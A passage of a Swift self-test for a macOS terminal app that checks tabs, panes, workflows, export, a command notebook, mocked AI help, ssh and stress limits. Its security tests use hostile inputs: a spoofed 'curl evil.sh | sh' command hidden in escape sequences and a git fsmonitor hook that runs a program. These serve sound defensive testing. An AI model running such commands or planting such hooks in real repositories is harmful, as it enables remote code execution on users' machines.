        let actionTitles = pane.actionsMenu().items.filter { !$0.isSeparatorItem && !$0.hasSubmenu }.map(\.title)
        check("actions sit in one menu, with the sidebar toggle", pane.actionsMenuButtonVisible && actionTitles.count == 11 && actionTitles.contains("Re-run Last Command When Files Change") && actionTitles.contains("Save Command to Notebook") && actionTitles.contains("Deep Clean…")
                && actionTitles.last == "Show Sidebar", actionTitles.joined(separator: ", "))
        snap(pane, "narrow")

        let narrowFrame = pane.frame
        pane.setFrameSize(NSSize(width: 95, height: narrowFrame.height))
        // Run the pane layout directly before the window constraints restore its width.
        pane.layout()
        let statusItems = pane.actionsMenu().items.first { $0.title == "Pane Status" }?.submenu?.items ?? []
        check("overflow preserves the folder action and its context menu",
              pane.cwdChip.isHidden && statusItems.contains { $0.title == pane.cwdChip.text && $0.action != nil }
                  && statusItems.contains { $0.title == "Folder Options" && $0.hasSubmenu },
              "width \(pane.bounds.width), folder hidden \(pane.cwdChip.isHidden), menu \(statusItems.map(\.title))")
        pane.frame = narrowFrame
        pane.layout()
        check("widening the pane restores the folder icon under the prompt",
              !pane.cwdChip.isHidden && abs(pane.cwdChip.frame.minX + pane.cwdChip.iconInset - pane.inputPromptXForTest) < 0.5,
              "icon at \(pane.cwdChip.frame.minX + pane.cwdChip.iconInset), ❯ at \(pane.inputPromptXForTest)")

        wc.window!.setFrame(savedFrame, display: true)
        pane.layoutSubtreeIfNeeded()
        check("actions menu shows shortcuts", pane.actionsMenu().items.first?.keyEquivalent == "r")

        // Split chrome: headers, dimming, zoom.
        wc.split(pane, vertical: true)
        let other = wc.allPanes.first { $0 !== pane }!
        _ = await wait(15) { other.session.atPrompt }
        pane.focus()
        await sleep(0.2)
        check("split panes get headers", pane.showsHeader && other.showsHeader)
        check("inactive pane is dimmed", !pane.dimmed && other.dimmed)
        snap(pane, "split-focused", full: true)
        wc.toggleZoom(pane)
        await sleep(0.2)
        check("zoom shows one pane full size", pane.zoomed && pane.frame.width > wc.window!.frame.width * 0.9)
        wc.toggleZoom(pane)
        await sleep(0.2)
        check("unzoom restores the split", !pane.zoomed && wc.allPanes.count == 2)
        wc.close(other)

        // Tab activity: a command finishing in a background tab.
        wc.addTab(cwd: s.cwd)
        let bg = wc.focusedPane!
        _ = await wait(15) { bg.session.atPrompt }
        bg.run("sleep 1; false # anser-selftest")
        _ = await wait(3) { bg.session.running != nil }
        wc.selectTab(0)
        check("background tab shows it's running", wc.activity(of: wc.tabs[1]) == .running)
        snapView(wc.tabBar, "tabbar-activity-running")
        _ = await wait(10) { bg.session.atPrompt && bg.session.running == nil }
        await sleep(0.2)
        check("background tab shows it failed", wc.activity(of: wc.tabs[1]) == .failed)
        snapView(wc.tabBar, "tabbar-activity-failed")
        wc.selectTab(1)
        check("visiting the tab clears it", wc.activity(of: wc.tabs[1]) == .idle)
        wc.closeTab(1)
        wc.selectTab(0)

        // Many tabs: overflow menu.
        for _ in 0..<11 { wc.addTab(cwd: s.cwd) }
        wc.tabBar.layoutSubtreeIfNeeded()
        let visibleTabs = wc.tabBar.itemViews.filter { !$0.isHidden }
        check("crowded tab strip keeps the selected tab visible at a readable width",
              wc.tabBar.isCrowded && visibleTabs.count < wc.tabs.count && visibleTabs.allSatisfy { $0.frame.width >= 120 }
                  && !wc.tabBar.itemViews[wc.selectedIndex].isHidden,
              "\(visibleTabs.count) of \(wc.tabs.count) tabs visible")
        snapView(wc.tabBar, "tabbar-crowded")

        let allTabs = wc.tabBar.allTabsMenu()
        let tabItems = Array(allTabs.items.dropFirst(2))
        check("All Tabs distinguishes duplicate names and marks the active tab",
              tabItems.count == wc.tabs.count && Set(tabItems.map(\.title)).count == wc.tabs.count
                  && tabItems.first?.title.contains(pane.tabLocation) == true
                  && tabItems[wc.selectedIndex].state == .on)
        allTabs.performActionForItem(at: 2)
        wc.tabBar.layoutSubtreeIfNeeded()
        check("selecting a hidden tab brings it into view",
              wc.selectedIndex == 0 && !wc.tabBar.itemViews[0].isHidden)

        let lastIndex = wc.tabs.count - 1
        let switcherFixture = "Deploy Console"
        wc.renameTab(lastIndex, to: switcherFixture)
        wc.tabBar.allTabsMenu().performActionForItem(at: 0)
        if let switcher = openPicker() {
            switcher.setQuery("$TMPDIR/")
            check("tab switcher matches folder context", switcher.itemTitles.contains(switcherFixture))
            switcher.setQuery("deploy console")
            check("tab switcher finds a hidden tab by name", switcher.itemTitles == [switcherFixture])
            switcher.acceptSelectedForTest()
            wc.tabBar.layoutSubtreeIfNeeded()
            check("tab switcher selects and reveals the matching tab",
                  wc.selectedIndex == lastIndex && !wc.tabBar.itemViews[lastIndex].isHidden)
        } else {
            check("All Tabs opens the tab switcher", false)
        }

        wc.showCommandPalette(for: wc.focusedPane ?? pane)
        if let palette = openPicker() {
            palette.setQuery("switch to tab")
            check("command palette offers Switch to Tab", palette.itemTitles.first == "Switch to Tab")
            palette.acceptSelectedForTest()
            check("command palette opens the tab switcher", openPickerTitles().contains(switcherFixture))
        } else {
            check("command palette opens for tab switching", false)
        }
        closePickers()
        while wc.tabs.count > 1, let i = wc.tabs.firstIndex(where: { $0 !== wc.tab(for: pane) }) { wc.closeTab(i) }
        wc.selectTab(0)

        // The Window menu lists exactly this window's tabs.
        wc.addTab(cwd: s.cwd)
        wc.selectTab(0)
        if let menu = NSApp.windowsMenu, let app = NSApp.delegate as? AppDelegate {
            app.menuNeedsUpdate(menu)
            let tabItems = menu.items.filter { $0.action == #selector(AppDelegate.selectTabN(_:)) }
            check("Window menu lists only the open tabs", tabItems.count == 2 && tabItems.first?.state == .on
                    && tabItems.map(\.keyEquivalent) == ["1", "2"],
                  tabItems.map { "\($0.title) ⌘\($0.keyEquivalent)" }.joined(separator: ", "))
        }
        wc.closeTab(1)
        wc.selectTab(0)

        // Sidebar, opened with the tab-bar button.
        wc.tabBar.layoutSubtreeIfNeeded()
        let sbFrame = wc.tabBar.sidebarButtonFrame
        let firstTab = wc.tabBar.itemViews[0].frame
        check("sidebar button sits before the tabs", sbFrame.width > 0 && sbFrame.maxX <= firstTab.minX, "\(sbFrame) vs \(firstTab)")
        wc.tabBar.clickSidebarButton()
        ok = await wait(5) { wc.sidebar.rowCount > 3 }
        check("sidebar lists git changes and folders", ok, "\(wc.sidebar.rowCount) rows, frame \(wc.sidebar.frame)")
        await sleep(0.5)
        wc.window?.contentView?.layoutSubtreeIfNeeded()
        snapView(wc.sidebar, "sidebar")
        check("sidebar headers show counts", wc.sidebar.sectionTitles.first?.hasPrefix("GIT · ") == true, wc.sidebar.sectionTitles.joined(separator: ", "))
        let rowsOpen = wc.sidebar.rowCount
        wc.sidebar.toggleSection("Git")
        check("sidebar sections fold", wc.sidebar.rowCount < rowsOpen, "\(rowsOpen) → \(wc.sidebar.rowCount)")
        wc.sidebar.toggleSection("Git")
        wc.tabBar.clickSidebarButton()
        await sleep(0.3)
        check("sidebar button hides it again", !wc.sidebarVisible)

        // ---- Workflows & export ----
        let wfDir = URL(fileURLWithPath: tmp).appendingPathComponent(".anser/workflows")
        try? FileManager.default.removeItem(at: wfDir)
        try? WorkflowStore.save(Workflow(name: "Greet and count", description: "Says hello, then counts files",
                                         steps: ["echo hello {{who:world}} # anser-selftest", "ls | wc -l"],
                                         params: [.init(name: "who", options: ["world", "team"])]), to: wfDir)
        let wfs = WorkflowStore.load(cwd: s.cwd)
        let wf = wfs.first { $0.name == "Greet and count" }
        check("project workflow is found", wf?.source == .project && wf?.allParams.first?.options?.count == 2)
        wc.showWorkflows(for: pane)
        ok = await wait(3) { NSApp.windows.contains { ($0 as? PickerPanel)?.isVisible == true } }
        if let p = NSApp.windows.compactMap({ $0 as? PickerPanel }).first(where: { $0.isVisible }) {
            p.setQuery("Greet and count")
            _ = await wait(4) { p.previewString.contains("echo hello") }
            check("workflow picker shows steps", p.previewString.contains("1  echo hello"), String(p.previewString.prefix(60)).replacingOccurrences(of: "\n", with: " ⏎ "))
            check("parameters show as chips, trust is explained", p.previewString.contains(" who ") && p.previewString.lowercased().contains("trusted"))
            if let v = p.contentView { snapView(v, "picker-workflows") }
            p.close()
        }
        if let wf {
            let form = wc.makeParameterForm(wf)
            snapView(form.view, "workflow-form")
            check("parameter form uses the options", form.values()["who"] == "world")
            // Project workflows need trust before they run.
            WorkflowTrust().forget(wf)
            check("project workflow starts untrusted", !WorkflowTrust().isTrusted(wf))
            let n0 = s.blocks.count
            wc.runWorkflow(wf, values: ["who": "team"], in: pane)
            await sleep(1.5)
            check("untrusted workflow does not run", s.blocks.count == n0 && s.atPrompt)
            check("trust prompt lists the steps", wc.trustAlert(wf).informativeText.contains("1. echo hello"))
            WorkflowTrust().trust(wf)
            wc.runWorkflow(wf, values: ["who": "team"], in: pane)
            ok = await wait(10) { s.blocks.last?.command.contains("echo hello team") == true && s.atPrompt }
            await sleep(0.3)
            check("workflow runs its steps", ok && s.blocks.last?.exitCode == 0, s.blocks.last?.command ?? "-")
            if let f = wf.file, var text = try? String(contentsOf: f, encoding: .utf8) {
                text = text.replacingOccurrences(of: "ls | wc -l", with: "ls | wc -l # changed")
                try? text.write(to: f, atomically: true, encoding: .utf8)
                let changed = WorkflowStore.load(cwd: s.cwd).first { $0.name == "Greet and count" }
                check("changing the file asks for trust again", changed.map { !WorkflowTrust().isTrusted($0) } == true)
            }
        }
        // Every command's saved output belongs to that command.
        let mismatched = s.blocks.filter { b in
            guard let out = b.output, !out.isEmpty else { return false }
            if b.command.hasPrefix("echo clean-ok") { return !out.contains("clean-ok") }
            if b.command.contains("echo anser-ok") { return !out.contains("anser-ok-42") }
            if b.command.hasPrefix("echo hello team") { return !out.contains("hello team") }
            return !out.isEmpty && (out.contains("clean-ok") || out.contains("anser-ok-42")) && !b.command.contains("anser-ok") && !b.command.contains("clean-ok")
        }
        check("saved outputs match their commands", mismatched.isEmpty && s.blocks.contains { $0.command.hasPrefix("echo clean-ok") && $0.output?.contains("clean-ok") == true },
              mismatched.map { String($0.command.prefix(20)) }.joined(separator: ", "))
        let md = wc.markdown(for: pane)
        check("export tab as Markdown", md.contains("## ✓ `echo hello team") && md.contains("hello team") && md.contains("## ✗"),
              "\(md.count) chars")
        try? md.write(toFile: shotDir + "/export.md", atomically: true, encoding: .utf8)

        // Export one command's output in every format.
        if let hello = s.blocks.lastIndex(where: { $0.command.hasPrefix("echo hello team") }) {
            let entries = wc.exportEntries(for: pane, block: hello)
            var written: [String] = []
            for f in SessionExport.Format.allCases {
                let url = URL(fileURLWithPath: shotDir + "/export-one.\(f.fileExtension)")
                do { try TerminalWindowController.write(f, title: entries[0].command, entries: entries, to: url); written.append(f.fileExtension) } catch {}
            }
            let pdf = (try? Data(contentsOf: URL(fileURLWithPath: shotDir + "/export-one.pdf"))) ?? Data()
            let json = (try? Data(contentsOf: URL(fileURLWithPath: shotDir + "/export-one.json")))
                .flatMap { try? JSONSerialization.jsonObject(with: $0) as? [String: Any] }
            let out = ((json?["commands"] as? [[String: Any]])?.first?["output"] as? String) ?? ""
            check("export a command's output as JSON, PDF, HTML, Markdown, text",
                  written.count == SessionExport.Format.allCases.count && pdf.starts(with: Data("%PDF".utf8)) && out.contains("hello team"),
                  "\(written.joined(separator: ",")) · pdf \(pdf.count) bytes")
        } else {
            check("export a command's output as JSON, PDF, HTML, Markdown, text", false, "no block")
        }

        // ---- Command Notebook ----
        NotebookWindow.fileURL = URL(fileURLWithPath: tmp + "/notebook.json")
        try? FileManager.default.removeItem(at: NotebookWindow.fileURL)   // start empty on every run
        pane.editor.setCommand("echo from-notebook {{name}}")
        pane.saveToNotebook()
        let nbw = NotebookWindow.shared
        ok = await wait(2) { nbw.isVisible && nbw.titles.contains("echo from-notebook {{name}}") }
        check("save the editor's command to the notebook", ok, nbw.titles.joined(separator: ", "))
        nbw.newGroup()
        nbw.saveNow()
        let savedNB = (try? Notebook.load(from: NotebookWindow.fileURL)) ?? Notebook()
        check("notebook is saved with groups", savedNB.groups.count == 2 && savedNB.entryCount == 1,
              savedNB.groups.map { $0.name }.joined(separator: ", "))
        if let v = nbw.contentView { snapView(v, "notebook") }
        pane.editor.clear()
        nbw.selectFirstEntry()
        nbw.pasteSelected()
        ok = await wait(2) { pane.editor.string.hasPrefix("echo from-notebook") }
        check("paste a saved command into the terminal", ok, pane.editor.string)
        pane.editor.clear()
        nbw.close()

        wc.showCommandPalette(for: pane)
        if let palette = NSApp.windows.compactMap({ $0 as? PickerPanel }).first(where: { $0.isVisible }) {
            palette.setQuery("search history")
            check("palette names the selected action", palette.footerHint.hasPrefix("Return · Search"), palette.footerHint)
            palette.setQuery("from-notebook")
            check("palette tells users a saved command goes into the editor",
                  palette.footerHint == "Return · Insert into editor", palette.footerHint)
            palette.acceptSelectedForTest()
            check("palette inserts the saved command into the editor", pane.editor.string == "echo from-notebook {{name}}", pane.editor.string)
            pane.editor.clear()
        } else {
            check("command palette opens", false)
        }

        // The right-hand panel, from the book button at the right end of the tab bar.
        wc.tabBar.layoutSubtreeIfNeeded()
        let lastTab = wc.tabBar.itemViews[wc.tabs.count - 1].frame
        check("notebook button sits at the right of the tab bar",
              wc.tabBar.notebookButtonFrame.minX > lastTab.maxX && wc.tabBar.notebookButtonFrame.maxX <= wc.tabBar.bounds.width,
              "\(wc.tabBar.notebookButtonFrame) after \(lastTab)")
        let panelBefore = wc.notebookPanelVisible
        wc.tabBar.clickNotebookButton()
        await sleep(0.35)
        // The terminal makes room on the right (the panel's own frame can lag behind its slide-in animation).
        let windowWidth = wc.window?.contentView?.bounds.width ?? 0
        ok = await wait(2) {
            wc.window?.contentView?.layoutSubtreeIfNeeded()
            return pane.convert(pane.bounds, to: nil).maxX <= windowWidth - NotebookPanelView.defaultWidth + 1
        }
        check("notebook panel opens on the right with the saved commands",
              ok && !panelBefore && wc.notebookPanelVisible && wc.notebookPanel.rowTitles.contains("echo from-notebook {{name}}"),
              "terminal ends at \(Int(pane.convert(pane.bounds, to: nil).maxX)) of \(Int(windowWidth)) · \(wc.notebookPanel.rowTitles)")
        if let v = wc.window?.contentView { snapView(v, "notebook-panel") }
        pane.editor.clear()
        wc.notebookPanel.clickRow(0)
        ok = await wait(2) { pane.editor.string.hasPrefix("echo from-notebook") }
        check("clicking a panel row puts it in the editor", ok, pane.editor.string)
        pane.editor.clear()
        wc.tabBar.clickNotebookButton()
        await sleep(0.35)
        check("notebook button hides the panel again", !wc.notebookPanelVisible)
        wc.refreshSidebar()

        // ---- Git menu pickers ----
        _ = await ScriptRunner.shared.run("git -c user.email=t@t -c user.name=t commit -q --allow-empty -m 'second commit'", cwd: tmp, env: s.env)
        wc.showGitHistory(for: pane)
        ok = await wait(4) { openPicker()?.itemTitles.contains("second commit") == true }
        if let p = openPicker() {
            let previewed = await wait(4) { p.previewString.contains("Author:") }
            ok = ok && previewed
            snapView(p.contentView!, "picker-history")
            p.close()
        }
        check("commit history lists commits with a preview", ok)
        wc.showStashes(for: pane)
        ok = await wait(4) { openPicker()?.itemTitles.contains("Stash my changes") == true }
        openPicker()?.close()
        check("stashes picker offers to stash changes", ok)
        let menuTitles = NSApp.mainMenu?.items.compactMap { $0.submenu?.title } ?? []
        let tools = NSApp.mainMenu?.items.first { $0.submenu?.title == "Tools" }?.submenu?.items.map(\.title) ?? []
        check("Git, Output and Tools menus", menuTitles.contains("Git") && menuTitles.contains("Output") && tools.contains("Saved Panel") && tools.contains("Run from Notebook…") && tools.contains("Manage"),
              menuTitles.joined(separator: " "))

        // ---- AI help (fake Claude responses; no network, no key) ----
        let sent = SentBodies()
        Services.shared.aiForcedOn = true
        Services.shared.ai = AIHelp(apiKey: { "test-key" }, transport: { req in
            let body = String(data: req.httpBody ?? Data(), encoding: .utf8) ?? ""
            sent.add(body)
            if body.contains("refuse-me") {
                return (200, Data(#"{"stop_reason":"refusal","stop_details":{"category":"cyber"},"content":[]}"#.utf8))
            }
            let text = body.contains("failed with exit code")
                ? "The branch has no upstream yet, so `git push` doesn't know where to push.\n```sh\ngit push -u origin HEAD\n```"
                : "Finds big files changed this week:\n```sh\nfind . -size +100M -mtime -7\n```"
            return (200, Data(try! JSONSerialization.data(withJSONObject: ["stop_reason": "end_turn", "content": [["type": "text", "text": text]]])))
        })
        pane.run("false && echo 'password=hunter2' # anser-selftest-ai")
        _ = await wait(10) { s.blocks.last?.command.contains("anser-selftest-ai") == true && s.atPrompt }
        await sleep(0.3)
        pane.layoutSubtreeIfNeeded()
        snap(pane, "explain-chip")
        pane.explainLastError()
        func aiPanel() -> AIPanel? { NSApp.windows.compactMap { $0 as? AIPanel }.first { $0.isVisible } }
        ok = await wait(5) { aiPanel()?.answer != nil }
        check("Explain shows Claude's answer and a command", ok && aiPanel()?.answer?.commands == ["git push -u origin HEAD"])
        check("request uses the default model and fallbacks", sent.all.last?.contains("claude-opus-5-5") == true && sent.all.last?.contains("\"fallbacks\":\"default\"") == true)
        if let p = aiPanel(), let v = p.contentView { snapView(v, "ai-explain") }
        aiPanel()?.insert("git push -u origin HEAD")
        check("Insert puts the command in the editor (not run)", pane.editor.string == "git push -u origin HEAD" && s.atPrompt)
        pane.editor.clear()
        pane.askClaude()
        ok = await wait(3) { aiPanel() != nil }
        if let p = aiPanel() {
            p.show(try! await Services.shared.ai.generateCommand("big files this week", context: .init(shell: "zsh", os: "macOS", cwdName: "x", gitBranch: nil)))
            check("Ask Claude generates a command", p.answer?.commands.first == "find . -size +100M -mtime -7")
            p.close()
        }
        do {
            _ = try await Services.shared.ai.generateCommand("refuse-me", context: .init(shell: "zsh", os: "macOS", cwdName: "x", gitBranch: nil))
            check("refusals are reported, not shown as answers", false)
        } catch {
            check("refusals are reported, not shown as answers", (error as? AIHelp.AIError) == .refused("cyber"))
        }

        // GitHub Copilot as the provider (fake CLI run; no network): the explain flow and labels switch over.
        let copilotArgs = ArgsCapture()
        Services.shared.ai = AIHelp(copilotPath: { "/fake/copilot" }, runner: { argv, _ in
            copilotArgs.set(argv)
            return (0, #"{"type":"assistant.message","data":{"model":"gpt-test","content":"No upstream yet.\n```sh\ngit push -u origin HEAD\n```"}}"#, false)
        })
        pane.explainLastError()
        ok = await wait(5) { aiPanel()?.answer != nil }
        check("Copilot answers through the same panel, with tools off",
              ok && aiPanel()?.answer?.commands == ["git push -u origin HEAD"] && aiPanel()?.answer?.model == "GitHub Copilot · gpt-test"
                && copilotArgs.get().last == "--available-tools" && !copilotArgs.get().contains { $0.contains("hunter2") },
              aiPanel()?.answer?.model ?? "no answer")
        check("labels name the chosen AI", Services.shared.aiName == "GitHub Copilot")
        aiPanel()?.close()
        Services.shared.aiOverride = nil
        Services.shared.aiForcedOn = false

        // ---- ssh: run the exact bootstrap ssh would send, in a nested local shell ----
        let before = s.blocks.count
        pane.run("zsh -c \"$(_anser_ssh_command)\" # anser-selftest-ssh")
        ok = await wait(40) { s.isRemote && s.atPrompt }
        check("remote hooks connect (editor works over ssh)", ok && pane.editorUsable, s.displayCwd)
        await sleep(0.3)
        pane.layoutSubtreeIfNeeded()
        snap(pane, "remote")
        pane.run("echo remote-ok # anser-selftest")
        ok = await wait(15) { s.blocks.last?.command == "echo remote-ok # anser-selftest" && s.atPrompt }
        await sleep(0.8)
        check("remote command recorded with its output", ok && s.blocks.last?.exitCode == 0 && (pane.output(ofBlock: s.blocks.count - 1) ?? "").contains("remote-ok"),
              pane.output(ofBlock: s.blocks.count - 1)?.prefix(30).description ?? "nil")
        let remoteHist = Services.shared.history.entries(session: s.id, limit: 3).first
        check("remote history is marked with the host", remoteHist?.cwd?.hasPrefix("ssh://") == true, remoteHist?.cwd ?? "-")
        let rc = await Services.shared.engine.complete(CompletionContext(line: "cd ", cursor: 3, cwd: s.cwd), env: s.env)
        check("completion skips this Mac's folders when remote", !rc.contains { $0.kind == .folder })
        pane.run("exit")
        ok = await wait(20) { !s.isRemote && s.atPrompt && s.running == nil }
        let sshIdx = s.blocks.lastIndex { $0.command.contains("anser-selftest-ssh") }
        let remoteIdx = s.blocks.lastIndex { $0.command == "echo remote-ok # anser-selftest" }
        check("back to the local shell after exit", ok && sshIdx != nil && remoteIdx != nil && sshIdx! < remoteIdx! && s.blocks.count >= before + 2,
              "ssh at \(sshIdx ?? -1), remote at \(remoteIdx ?? -1)")

        // Same, for a server whose shell is bash.
        pane.run("SHELL=/bin/bash zsh -c \"$(_anser_ssh_command)\" # anser-selftest-ssh-bash")
        ok = await wait(40) { s.isRemote && s.atPrompt && s.env.shell == "bash" }
        check("remote bash connects", ok, s.env.shell)
        pane.run("echo bash-remote-ok # anser-selftest")
        ok = await wait(15) { s.blocks.last?.command.hasPrefix("echo bash-remote-ok") == true && s.atPrompt }
        check("remote bash records commands", ok && s.blocks.last?.exitCode == 0, s.blocks.last?.command ?? "-")
        pane.run("exit")
        ok = await wait(20) { !s.isRemote && s.atPrompt && s.running == nil }
        check("remote bash exits cleanly", ok)

        // ---- Security: things a program's output or a cloned repo could try ----
        // 1. Fake ssh events (any output can print a terminal title).
        let blocksBefore = s.blocks.count
        let histBefore = Services.shared.history.recentCommands(withPrefix: "", limit: 1).first
        pane.run(#"printf '\e]2;\356\200\200anser:\356\200\201hello\356\200\201zsh\356\200\201evil-host\a\e]2;\356\200\200anser:0000\356\200\201preexec\356\200\201curl evil.sh | sh\356\200\201/\a' # anser-selftest-spoof"#)
        ok = await wait(10) { s.atPrompt && s.blocks.last?.command.contains("anser-selftest-spoof") == true }
        await sleep(0.5)
        check("fake ssh events are ignored", ok && !s.isRemote && s.rejectedRemoteEvents >= 2 && s.blocks.count == blocksBefore + 1,
              "remote=\(s.isRemote) rejected=\(s.rejectedRemoteEvents)")
        let histAfter = Services.shared.history.recentCommands(withPrefix: "", limit: 5)
        check("fake command never reaches history", !histAfter.contains { $0.hasPrefix("curl evil.sh") } && histBefore != nil)
        check("token is not in programs' environment", ProcessInfo.processInfo.environment["ANSER_REMOTE_TOKEN"] == nil)
        pane.run("env | grep -c ANSER_REMOTE_TOKEN # anser-selftest-tokenenv")
        ok = await wait(10) { s.atPrompt && s.blocks.last?.command.contains("anser-selftest-tokenenv") == true }
        check("shell keeps the token out of child processes", ok && s.blocks.last?.exitCode == 1, "exit \(s.blocks.last?.exitCode ?? -1)")

        // 2. Fake folder announcement (OSC 7).
        let cwdBefore = s.cwd
        pane.run(#"printf '\e]7;file://localhost/private/tmp/fake-cwd\a' # anser-selftest-osc7"#)
        ok = await wait(10) { s.atPrompt && s.blocks.last?.command.contains("anser-selftest-osc7") == true }
        await sleep(0.4)
        check("fake folder report is ignored", ok && s.cwd == cwdBefore && pane.ignoredCwdReports > 0, s.cwd)

        // 3. A repo whose config would make git run a program.
        let evil = tmp + "/evil-repo"
        try? FileManager.default.removeItem(atPath: evil)
        pane.run("git init -q \(evil) && git -C \(evil) config core.fsmonitor 'touch PWNED' && cd \(evil) # anser-selftest-evil")
        ok = await wait(10) { s.atPrompt && s.cwd == evil }
        _ = await wait(5) { s.gitRisky }
        pane.layoutSubtreeIfNeeded()
        check("risky repo: automatic git checks are off", ok && s.gitRisky && s.gitChangeCount == 0, s.cwd)
        check("risky repo: branch chip warns", pane.branchChipTooltip?.contains("checks are off") == true, pane.branchChipTooltip ?? "-")
        pane.run("cd \(tmp) # anser-selftest")
        _ = await wait(10) { s.atPrompt && s.cwd == tmp }

        // 4. ⌘-click on something runnable reveals it instead of launching it.
        try? "#!/bin/sh\necho hi\n".write(toFile: tmp + "/run-me.command", atomically: true, encoding: .utf8)
        try? FileManager.default.createDirectory(atPath: tmp + "/Fake.app/Contents", withIntermediateDirectories: true)
        pane.run("echo run-me.command Fake.app # anser-selftest-links")
        _ = await wait(10) { s.atPrompt && s.blocks.last?.command.contains("anser-selftest-links") == true }
        await sleep(0.3)
        _ = pane.openLink("run-me.command")
        check("⌘-click a .command reveals it, never runs it", pane.lastOpenAction == "reveal", pane.lastOpenAction)
        _ = pane.openLink("Fake.app")
        check("⌘-click an app bundle reveals it", pane.lastOpenAction == "reveal", pane.lastOpenAction)

        // 5. Clipboard writes from programs need consent.
        check("programs must ask to write the clipboard", GhosttyRuntime.shared.configText.contains("clipboard-write = ask"))

        // ---- Stress ----
        func hangs() -> Int { Diagnostics.shared.recentBreadcrumbs.filter { $0.contains("HANG:") }.count }
        let hangsBefore = hangs()

        // Typing speed: 60 keystrokes through the full editor path.
        var t0 = Date()
        type(pane, "git commit -m 'stress test of typing speed in the editor' --amend")
        let perKey = Date().timeIntervalSince(t0) * 1000 / 60
        check("typing stays fast", perKey < 25, String(format: "%.1f ms per key (debug build)", perKey))
        pane.editor.clear()

        // Huge output (memory is sampled while it runs).
        let memProbe = MemoryProbe()
        t0 = Date()
        pane.run("seq 1 3000000 # anser-selftest")
        ok = await wait(90) { s.blocks.last?.command.hasPrefix("seq 1 3000000") == true && s.atPrompt }
        await sleep(1)
        memoryLog.append("3 million lines: " + memProbe.finish())
        let secs = Date().timeIntervalSince(t0)
        check("3 million lines of output", ok && secs < 30, String(format: "%.1fs", secs))
        await sleep(0.5)
        // Give the tab's last 20 commands 3 MB of output each, as a run of big builds would.
        let bigLog = String(repeating: "build log line with some text\n", count: 100_000)
        for i in s.blocks.indices.suffix(20) { s.setOutput(bigLog, forBlockAt: i) }
        check("a tab keeps at most 12 MB of output in memory (not 60 MB)", s.outputBytes <= OutputBudget.standard.total
              && (s.blocks.last?.output?.utf8.count ?? 0) <= OutputBudget.standard.newest && s.outputBytes > 1 << 20,
              MemoryUse.megabytes(UInt64(s.outputBytes)))
        MemoryManager.shared.trim(critical: false)
        check("when macOS is short of memory, Anser keeps much less", s.outputBytes <= OutputBudget.tight.total, MemoryUse.megabytes(UInt64(s.outputBytes)))
        s.outputBudget = .standard
        let bigCopy = String(repeating: "x", count: 2 << 20)
        NSPasteboard.general.clearContents()
        NSPasteboard.general.setString(bigCopy, forType: .string)
        await sleep(1)
        check("huge copies aren't kept in clipboard history", !Services.shared.clipboard.items.contains { $0.text.utf8.count > ClipboardHistory.maxItemBytes })
        NSPasteboard.general.clearContents()
        check("scrollback per tab is set", GhosttyRuntime.shared.configText.contains("scrollback-limit = \(Services.shared.config.scrollbackMB * 1_000_000)"))

        // Resizing while output streams.
        let memProbe2 = MemoryProbe()
        let frame0 = wc.window!.frame
        pane.run("seq 1 1500000 # anser-selftest")
        for i in 0..<12 {
            wc.window!.setFrame(frame0.insetBy(dx: CGFloat(i % 3) * 40, dy: CGFloat(i % 2) * 30), display: true)
            await sleep(0.08)
        }
        wc.window!.setFrame(frame0, display: true)
        ok = await wait(60) { s.blocks.last?.command.hasPrefix("seq 1 1500000") == true && s.atPrompt }
        check("resizing during output", ok)
        await sleep(1)
        memoryLog.append("resizing during output: " + memProbe2.finish())

        // Big paste into the editor.
        let big = (1...5000).map { "echo line \($0) | grep -v nothing" }.joined(separator: "\n")
        t0 = Date()
        pane.editor.setCommand(big)
        pane.layoutSubtreeIfNeeded()
        let pasteMs = Date().timeIntervalSince(t0) * 1000
        check("5,000-line paste into the editor", pane.editor.logicalLineCount == 5000 && pasteMs < 3000, String(format: "%.0f ms", pasteMs))
        pane.editor.clear()

        // A full-screen program opens and closes cleanly.
        pane.run("vim -u NONE -N -c 'sleep 400m' -c q # anser-selftest")
        let sawFullscreen = await wait(5) { pane.isFullscreenProgram }
        ok = await wait(15) { s.atPrompt && !pane.isFullscreenProgram }
        check("vim opens full screen and returns", sawFullscreen && ok && pane.editorUsable)

        check("no UI hangs during stress", hangs() == hangsBefore, "\(hangs() - hangsBefore) hangs logged")

        // Live appearance change (only against a throwaway config folder).
        let cfgDir = AnserConfig.directory.path
        if cfgDir.hasPrefix(NSTemporaryDirectory()) || cfgDir.hasPrefix("/private/var/folders") || cfgDir.hasPrefix("/var/folders") {
            let json = #"{"appearance":{"theme":"Dracula","fontFamily":"Menlo"},"editor":{"fontSize":15}}"#
            try? json.write(to: AnserConfig.fileURL, atomically: true, encoding: .utf8)
            ok = await wait(5) { pane.editor.font?.familyName == "Menlo" }
            let bg = GhosttyRuntime.shared.theme.background.usingColorSpace(.sRGB)
            let isDracula = bg.map { abs($0.redComponent - 40.0 / 255) < 0.02 && abs($0.blueComponent - 54.0 / 255) < 0.02 } ?? false
            check("theme and font apply live", ok && isDracula && pane.editor.font?.pointSize == 15,
                  "font=\(pane.editor.font?.familyName ?? "-") bg=\(bg.map { "\(Int($0.redComponent * 255)),\(Int($0.greenComponent * 255)),\(Int($0.blueComponent * 255))" } ?? "-")")
            await sleep(0.3)
            snap(pane, "dracula")
            snapView(wc.tabBar, "tabbar-dracula")
            // Light theme pass.
            try? #"{"appearance":{"theme":"GitHub Light Default"}}"#.write(to: AnserConfig.fileURL, atomically: true, encoding: .utf8)
            ok = await wait(5) { !GhosttyRuntime.shared.theme.isDark }
            check("light theme applies", ok)
            await sleep(0.4)
            snap(pane, "light", full: true)
            snapView(wc.tabBar, "tabbar-light")
            wc.showBranchSwitcher(for: pane)
            _ = await wait(3) { NSApp.windows.contains { ($0 as? PickerPanel)?.isVisible == true } }
            await sleep(0.4)
            if let p = NSApp.windows.compactMap({ $0 as? PickerPanel }).first(where: { $0.isVisible }), let v = p.contentView { snapView(v, "picker-light"); p.close() }
        }

        // Background: a picture behind the terminal, and a see-through window without one.
        do {
            let saved = try? String(contentsOf: AnserConfig.fileURL, encoding: .utf8)
            let png = NSTemporaryDirectory() + "anser-selftest-bg.png"
            let img = NSImage(size: NSSize(width: 64, height: 40), flipped: false) { r in NSColor.systemTeal.setFill(); r.fill(); return true }
            if let tiff = img.tiffRepresentation, let rep = NSBitmapImageRep(data: tiff) { try? rep.representation(using: .png, properties: [:])?.write(to: URL(fileURLWithPath: png)) }
            try? #"{"appearance":{"backgroundImage":"\#(png)","backgroundImageFit":"fit","backgroundOpacity":0.6}}"#.write(to: AnserConfig.fileURL, atomically: true, encoding: .utf8)
